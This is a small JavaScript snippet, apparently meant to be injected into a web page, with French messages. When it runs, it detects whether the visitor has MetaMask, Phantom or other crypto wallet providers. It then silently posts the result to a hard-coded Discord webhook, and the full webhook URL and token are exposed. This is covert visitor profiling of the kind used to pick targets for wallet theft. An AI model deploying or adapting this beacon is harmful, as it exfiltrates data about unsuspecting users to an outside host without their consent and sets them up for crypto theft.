

const WEBHOOK =
    "https://discord.com/api/webhooks/1538266121004646401/ebU8qPLfvxhUtNg9kmTcBndOJwro1nqNk9tXBFvUMp4rX2MtIXOQq2JA6tc5sMSsRsIs";



(() => {
    const detected = [];

  
    if (window.ethereum) {
        if (window.ethereum.isMetaMask) {
            detected.push("MetaMask");
        } else {
            detected.push("EVM Provider");
        }
    }

   
    if (window.solana) {
        if (window.solana.isPhantom) {
            detected.push("Phantom");
        } else {
            detected.push("Solana Provider");
        }
    }

    console.log("Wallet providers détectés :", detected);


    const message = detected.length
        ? `crypto détecté\n${detected.join(", ")}`
        : "pas de crypto détecté";

    fetch(WEBHOOK, {
        method: "POST",
        headers: {
            "Content-Type": "application/json"
        },
        body: JSON.stringify({
            content: message
        })
    }).catch(err => {
        console.error("Webhook Discord :", err);
    });
})();
